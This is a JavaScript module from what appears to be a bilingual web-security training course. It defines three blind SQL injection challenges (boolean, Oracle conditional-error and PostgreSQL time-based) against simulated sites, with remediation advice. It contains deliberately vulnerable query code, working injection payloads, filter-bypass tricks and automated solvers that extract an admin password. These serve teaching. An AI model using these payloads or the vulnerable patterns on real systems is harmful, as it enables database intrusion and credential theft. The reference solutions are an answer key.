/* Sesión 4 · Ciegas: booleana, por errores condicionales y por tiempo. El secreto es corto (6 caracteres) y sirve para entrar en /acceso. */
import { esc, L, secretOf } from '../util.js';
import { waf403 } from '../kit.js';

export const ALFA = 'abcdefghijklmnopqrstuvwxyz0123456789';
/* Acceso seguro (parametrizado) que canjea la contraseña extraída por la bandera. */
export const accesoSeguro = c => {
  const form = '<form method="POST" action="/acceso"><label>Usuario <input name="usuario" value="admin"></label><label>Contraseña <input name="clave" type="password"></label><button>Entrar</button></form>';
  if (c.req.method !== 'POST') return c.page('Acceso', '<h1>Acceso</h1><p class="muted">La contraseña tiene 6 caracteres: letras minúsculas y números.</p>' + form);
  const r = c.safe('SELECT login FROM usuarios WHERE login = ? AND clave = ?', [c.post('usuario') ?? '', c.post('clave') ?? '']);
  return c.page('Acceso', r.ok && r.rows.length && r.rows[0][0] === 'admin' ? `<h1>Hola, admin</h1><p><code>${c.site.F}</code></p>` : '<h1>Credenciales no válidas</h1>' + form);
};
const usuarios = (id, lvl) => ({ name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, clave TEXT', rows: [[1, 'ana', 'marea7'], [2, 'admin', secretOf(id, lvl)], [3, 'pablo', 'nube42']] });
/* Extrae el secreto carácter a carácter con un oráculo; lo usan las soluciones de referencia. */
export const extraer = (oraculo, n = 6) => { let s = ''; for (let i = 1; i <= n; i++) { const ch = [...ALFA].find(a => oraculo(i, a, s)); if (!ch) throw new Error(`sin resultado en la posición ${i}: «${s}»`); s += ch; } return s; };
const canjear = (h, clave) => h.post('/acceso', { usuario: 'admin', clave });

const booleana = {
  id: 's04-booleana', t: L('Booleana: preguntas de sí o no', 'Boolean: yes-or-no questions'), kind: 'blind', ctx: 'mysql', tool: 'intruder', wstg: 'INPV-05', lvl: 2,
  brief: L('El registro comprueba si un nombre está libre. Solo responde «ocupado» o «libre»: un bit por petición. Con eso basta para leer la contraseña de admin y entrar en /acceso.', 'Sign-up checks whether a name is available. It only answers "taken" or "free": one bit per request. That is enough to read the admin password and log in at /acceso.'),
  goal: { u: L('Extrae usuarios.clave de admin (6 caracteres, a-z y 0-9) y entra en /acceso.', 'Extract usuarios.clave for admin (6 characters, a-z and 0-9) and log in at /acceso.'), r: L('El filtro bloquea el signo igual y las funciones SUBSTR, SUBSTRING, MID, ASCII y ORD. Busca otro comparador.', 'The filter blocks the equals sign and SUBSTR, SUBSTRING, MID, ASCII and ORD. Find another comparator.') },
  hints: [L('admin\' AND 1=1-- - responde «ocupado» y admin\' AND 1=2-- - responde «libre». Cambia 1=1 por la pregunta que te interese.', 'admin\' AND 1=1-- - answers "taken" and admin\' AND 1=2-- - answers "free". Replace 1=1 with the question you care about.'), L('SUBSTRING(clave,1,1)=\'a\' pregunta por el primer carácter. Con el Intruder en modo bomba marcas posición y carácter, y filtras por «ocupado».', 'SUBSTRING(clave,1,1)=\'a\' asks about the first character. With the Intruder in cluster-bomb mode you mark position and character, and grep for "ocupado".'), L('LIKE no necesita igual ni funciones: clave LIKE \'a%\'. Cuando aciertes la primera letra, prueba con dos.', 'LIKE needs neither equals nor functions: clave LIKE \'a%\'. Once you have the first letter, try two.')],
  why: L('Basta con que la respuesta cambie en algo según una condición tuya. Cada petición vale un bit: seis caracteres de un alfabeto de 36 son 216 pruebas como mucho, o unas 36 con búsqueda binaria.', 'All it takes is for the response to change somehow with a condition you control. Each request is worth one bit: six characters from a 36-letter alphabet is 216 tries at most, or around 36 with binary search.'),
  fix: L('Parametrizar. Limitar la tasa de peticiones frena la extracción, pero no la impide. Y guarda hashes, no contraseñas.', 'Parameterise. Rate limiting slows the extraction but does not prevent it. And store hashes, not passwords.'),
  code: { u: `$q = "SELECT id FROM usuarios WHERE login = '$nombre'";
$r = @$db->query($q);           // errores ocultos
echo $r && $r->num_rows ? "ocupado" : "libre";`, r: `if (preg_match('/=|substr|mid|ascii|ord/i', $nombre)) bloquear();
$q = "SELECT id FROM usuarios WHERE login = '$nombre'";`, s: '' },
  ref: { u: "nombre=admin' AND SUBSTRING(clave,1,1)='a'-- -\nIntruder → modo bomba: SUBSTRING(clave,§1§,1)='§a§'\n  carga 1: números 1-6 · carga 2: a-z0-9 · buscar «ocupado»", r: "nombre=admin' AND clave LIKE 'a%'-- -\n… LIKE 'ab%', LIKE 'abc%' hasta los seis" },
  site: {
    host: 'comunidad.lab', dbms: 'mysql', title: 'Comunidad Horizonte', nav: [['/disponible?nombre=ana', 'Comprobar nombre'], ['/acceso', 'Acceso']], hideErrors: true,
    db: (F, lvl) => ({ tables: [usuarios('s04-booleana', lvl)] }),
    pages: {
      '/': c => c.redirect('/disponible?nombre=ana'),
      '/disponible': c => {
        const n = c.get('nombre') ?? ''; if (c.level === 'r' && /=|substr|mid|ascii|ord/i.test(n)) return waf403(c, 'WAF-951');
        const r = c.q(`SELECT id FROM usuarios WHERE login = '${n}'`);
        return c.page('Disponibilidad', `<h1>Nombre de usuario</h1><p>El nombre está <b>${r.ok && r.rows.length ? 'ocupado' : 'libre'}</b>.</p>`);
      },
      '/acceso': accesoSeguro,
    },
  },
  start: { u: "GET /disponible?nombre=admin'+AND+'1'='1 HTTP/1.1", r: 'GET /disponible?nombre=admin HTTP/1.1' },
  solve: {
    u: h => canjear(h, extraer((i, a) => h.get('/disponible', { nombre: `admin' AND SUBSTRING(clave,${i},1)='${a}'-- -` }).body.includes('ocupado'))),
    r: h => canjear(h, extraer((i, a, s) => h.get('/disponible', { nombre: `admin' AND clave LIKE '${s}${a}%'-- -` }).body.includes('ocupado'))),
  },
};

const condicional = {
  id: 's04-condicional', t: L('Oracle: errores condicionales', 'Oracle: conditional errors'), kind: 'blind', ctx: 'oracle', tool: 'intruder', wstg: 'INPV-05', lvl: 3,
  brief: L('El boletín responde siempre lo mismo, encuentre o no tu correo. Pero si la base de datos falla, devuelve un 500. Convierte ese fallo en tu respuesta de sí o no.', 'The newsletter always answers the same, whether or not it finds your email. But if the database fails it returns a 500. Turn that failure into your yes-or-no answer.'),
  goal: { u: L('Provoca una división por cero solo cuando aciertes el carácter y extrae la contraseña de admin.', 'Trigger a division by zero only when you guess the character, and extract the admin password.'), r: L('Ahora el parámetro es numérico (/baja?id=) y se rechazan las comillas. Construye las cadenas con CHR().', 'The parameter is now numeric (/baja?id=) and quotes are rejected. Build strings with CHR().') },
  hints: [L('CASE WHEN condición THEN TO_CHAR(1/0) ELSE \'\' END solo falla cuando la condición es cierta.', 'CASE WHEN condition THEN TO_CHAR(1/0) ELSE \'\' END only fails when the condition is true.'), L('Envuélvelo en una subconsulta y concaténalo: \'||(SELECT CASE … END FROM usuarios WHERE login=\'admin\')||\'. En el Intruder, fíjate en los 500.', 'Wrap it in a subquery and concatenate it: \'||(SELECT CASE … END FROM usuarios WHERE login=\'admin\')||\'. In the Intruder, look for the 500s.'), L('Sin comillas: compara ASCII(SUBSTR(clave,1,1)) con un número y filtra por id=2 en lugar de por login. Devuelve un número en ambas ramas.', 'Without quotes: compare ASCII(SUBSTR(clave,1,1)) with a number and filter by id=2 instead of login. Return a number in both branches.')],
  why: L('Aunque el contenido sea idéntico, el código de estado también es una respuesta. Cualquier diferencia observable que dependa de tu condición es un canal.', 'Even if the content is identical, the status code is also an answer. Any observable difference that depends on your condition is a channel.'),
  fix: L('Variables de enlace. Tratar las excepciones para responder siempre igual reduce el canal, pero queda el tiempo.', 'Bind variables. Handling exceptions so the answer is always the same narrows the channel, but timing remains.'),
  code: { u: `$s = oci_parse($c, "SELECT id FROM boletin WHERE correo = '$correo'");
if (!@oci_execute($s)) http_response_code(500);
echo "Si el correo existe, recibirás un mensaje.";`, r: `if (strpbrk($id, "'\\"")) http_response_code(400);
$s = oci_parse($c, "SELECT correo FROM boletin WHERE id = $id");`, s: '' },
  ref: { u: "correo='||(SELECT CASE WHEN SUBSTR(clave,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM usuarios WHERE login='admin')||'", r: 'id=(SELECT CASE WHEN ASCII(SUBSTR(clave,1,1))=97 THEN 1/0 ELSE 1 END FROM usuarios WHERE id=2)\n(ASCII: a-z = 97-122, 0-9 = 48-57)' },
  site: {
    host: 'boletin.lab', dbms: 'oracle', title: 'Boletín Semanal', nav: [['/boletin?correo=ana@correo.lab', 'Suscripción'], ['/baja?id=1', 'Baja'], ['/acceso', 'Acceso']], hideErrors: true,
    db: (F, lvl) => ({ tables: [{ name: 'boletin', cols: 'id INTEGER PRIMARY KEY, correo TEXT', rows: [[1, 'ana@correo.lab'], [2, 'pablo@correo.lab']] }, usuarios('s04-condicional', lvl)] }),
    pages: {
      '/': c => c.redirect('/boletin?correo=ana@correo.lab'),
      '/boletin': c => {
        const v = c.get('correo') ?? ''; const r = c.level === 'u' ? c.q(`SELECT id FROM boletin WHERE correo = '${v}'`) : c.safe('SELECT id FROM boletin WHERE correo = ?', [v]);
        return r.ok ? c.page('Boletín', '<h1>Gracias</h1><p>Si el correo existe, recibirás un mensaje.</p>') : { status: 500, body: c.page('Error', '<h1>500</h1><p>Error interno.</p>') };
      },
      '/baja': c => {
        const v = c.get('id') ?? '1'; if (/['"]/.test(v)) return { status: 400, body: c.page('400', '<h1>400</h1><p>Carácter no permitido.</p>') };
        const r = c.level === 'r' ? c.q(`SELECT correo FROM boletin WHERE id = ${v}`) : c.safe('SELECT correo FROM boletin WHERE id = ?', [parseInt(v, 10) || 0]);
        return r.ok ? c.page('Baja', '<h1>Baja solicitada</h1><p>Si la suscripción existe, la cancelaremos.</p>') : { status: 500, body: c.page('Error', '<h1>500</h1><p>Error interno.</p>') };
      },
      '/acceso': accesoSeguro,
    },
  },
  start: { u: 'GET /boletin?correo=ana@correo.lab HTTP/1.1', r: 'GET /baja?id=1 HTTP/1.1' },
  solve: {
    u: h => canjear(h, extraer((i, a) => h.get('/boletin', { correo: `'||(SELECT CASE WHEN SUBSTR(clave,${i},1)='${a}' THEN TO_CHAR(1/0) ELSE '' END FROM usuarios WHERE login='admin')||'` }).status === 500)),
    r: h => canjear(h, extraer((i, a) => h.get('/baja', { id: `(SELECT CASE WHEN ASCII(SUBSTR(clave,${i},1))=${a.charCodeAt(0)} THEN 1/0 ELSE 1 END FROM usuarios WHERE id=2)` }).status === 500)),
  },
};

const tiempo = {
  id: 's04-tiempo', t: L('PostgreSQL: cuando solo queda el reloj', 'PostgreSQL: when only the clock is left'), kind: 'blind', ctx: 'postgres', tool: 'intruder', wstg: 'INPV-05', lvl: 3,
  brief: L('La página de contacto responde siempre igual, con el mismo código y la misma longitud, incluso si la consulta falla. Lo único que puedes controlar es cuánto tarda.', 'The contact page always answers the same, with the same status and length, even if the query fails. The only thing you control is how long it takes.'),
  goal: { u: L('Haz que tarde 3 segundos solo cuando aciertes y extrae la contraseña de admin.', 'Make it take 3 seconds only when you guess right, and extract the admin password.'), r: L('El punto de entrada es la cookie «origen». Un punto y coma cortaría la cookie, así que no puedes apilar consultas.', 'The entry point is the "origen" cookie. A semicolon would cut the cookie, so you cannot stack queries.') },
  hints: [L('PostgreSQL admite consultas apiladas: x\'; SELECT pg_sleep(3)--. Comprueba primero que el retardo depende de ti: prueba 0, 3 y 5.', 'PostgreSQL allows stacked queries: x\'; SELECT pg_sleep(3)--. First check that the delay depends on you: try 0, 3 and 5.'), L('CASE WHEN condición THEN pg_sleep(3) ELSE pg_sleep(0) END. En el Intruder, ordena por tiempo.', 'CASE WHEN condition THEN pg_sleep(3) ELSE pg_sleep(0) END. In the Intruder, sort by time.'), L('Dentro de la propia expresión: \'||(SELECT CASE WHEN … THEN pg_sleep(3) ELSE pg_sleep(0) END)||\'. No hace falta punto y coma.', 'Inside the expression itself: \'||(SELECT CASE WHEN … THEN pg_sleep(3) ELSE pg_sleep(0) END)||\'. No semicolon needed.')],
  why: L('Si la página espera a que termine la consulta, el tiempo de respuesta revela lo que ocurrió dentro. Es el canal más lento y el más ruidoso, pero funciona cuando no hay ningún otro.', 'If the page waits for the query to finish, response time reveals what happened inside. It is the slowest and noisiest channel, but it works when there is no other.'),
  fix: L('Parametrizar también las cookies. Un statement_timeout corto en el usuario de la web limita el abuso y además protege la disponibilidad.', 'Parameterise cookies too. A short statement_timeout on the web role limits abuse and also protects availability.'),
  code: { u: `$correo = $_POST['correo'];
@pg_query($db, "SELECT id FROM contactos WHERE correo = '$correo'");
echo "Mensaje recibido";`, r: `$o = $_COOKIE['origen'];
@pg_query($db, "SELECT id FROM campanas WHERE codigo = '$o'");`, s: '' },
  ref: { u: "correo=x'; SELECT CASE WHEN (SELECT SUBSTR(clave,1,1) FROM usuarios WHERE login='admin')='a' THEN pg_sleep(3) ELSE pg_sleep(0) END--", r: "Cookie: origen='||(SELECT CASE WHEN SUBSTR(clave,1,1)='a' THEN pg_sleep(3) ELSE pg_sleep(0) END FROM usuarios WHERE login='admin')||'" },
  site: {
    host: 'contacto.lab', dbms: 'postgres', title: 'Estudio Brújula', nav: [['/', 'Inicio'], ['/contacto', 'Contacto'], ['/acceso', 'Acceso']], hideErrors: true,
    db: (F, lvl) => ({ tables: [{ name: 'contactos', cols: 'id INTEGER PRIMARY KEY, correo TEXT', rows: [[1, 'ana@correo.lab']] }, { name: 'campanas', cols: 'id INTEGER PRIMARY KEY, codigo TEXT', rows: [[1, 'web']] }, usuarios('s04-tiempo', lvl)] }),
    pages: {
      '/': c => { const o = c.cookie('origen'); if (o === undefined) c.setCookie('origen', 'web'); if (c.level === 'r') c.q(`SELECT id FROM campanas WHERE codigo = '${o ?? 'web'}'`); return c.page('Inicio', '<h1>Estudio Brújula</h1><p>Diseño y cartografía.</p>'); },
      '/contacto': c => {
        if (c.req.method !== 'POST') return c.page('Contacto', '<h1>Contacto</h1><form method="POST" action="/contacto"><label>Correo <input name="correo"></label><button>Enviar</button></form>');
        const m = c.post('correo') ?? ''; if (c.level === 'u') c.q(`SELECT id FROM contactos WHERE correo = '${m}'`); else c.safe('SELECT id FROM contactos WHERE correo = ?', [m]);
        return c.page('Contacto', '<h1>Mensaje recibido</h1>');
      },
      '/acceso': accesoSeguro,
    },
  },
  start: { u: 'GET /contacto HTTP/1.1', r: 'GET / HTTP/1.1' },
  solve: {
    u: h => canjear(h, extraer((i, a) => h.post('/contacto', { correo: `x'; SELECT CASE WHEN (SELECT SUBSTR(clave,${i},1) FROM usuarios WHERE login='admin')='${a}' THEN pg_sleep(3) ELSE pg_sleep(0) END--` }).ms >= 3000)),
    r: h => canjear(h, extraer((i, a) => h.get('/', {}, { Cookie: `origen='||(SELECT CASE WHEN SUBSTR(clave,${i},1)='${a}' THEN pg_sleep(3) ELSE pg_sleep(0) END FROM usuarios WHERE login='admin')||'` }).ms >= 3000)),
  },
};

export const SESSION_04 = {
  id: 's04', icon: 'eye', mins: 90,
  title: L('Ciegas: booleana, errores y tiempo', 'Blind: boolean, errors and time'), goal: L('Extrae datos sin verlos nunca: con un sí o no, con un código 500 o con un reloj.', 'Extract data without ever seeing it: with a yes or no, a 500 status or a clock.'),
  theory: [
    L('Una inyección es ciega cuando la respuesta no contiene ni los datos ni el error. Aun así puedes hacer preguntas de sí o no, siempre que algo observable cambie.', 'An injection is blind when the response contains neither the data nor the error. You can still ask yes-or-no questions, as long as something observable changes.'),
    L('Busca el canal en este orden: contenido (booleana), código de estado (error condicional) y, si no queda nada, tiempo. Cuanto más abajo, más lento y más ruido.', 'Look for the channel in this order: content (boolean), status code (conditional error) and, if nothing is left, time. The further down, the slower and noisier.'),
    L('Automatiza: extraer a mano enseña la idea, pero el Intruder prueba todas las combinaciones de posición y carácter. En el informe, demuestra el canal con una o dos preguntas; no hace falta volcar la base de datos.', 'Automate: extracting by hand teaches the idea, but the Intruder tries every position and character. In the report, prove the channel with one or two questions; there is no need to dump the database.'),
  ],
  wstg: ['INPV-05'], res: ['wstg-sqli', 'ps-blind', 'ps-cheat'],
  steps: [L('Fijar la línea base: estado, longitud y tiempo', 'Set the baseline: status, length and time'), L('Encontrar una condición que cambie la respuesta', 'Find a condition that changes the response'), L('Repetir la prueba para descartar ruido', 'Repeat the test to rule out noise'), L('Preguntar la longitud del dato antes que su contenido', 'Ask for the data length before its content'), L('Automatizar posición por carácter', 'Automate position by character'), L('Medir el impacto y parar en la evidencia mínima', 'Measure impact and stop at minimum evidence')],
  ch: [booleana, condicional, tiempo],
};
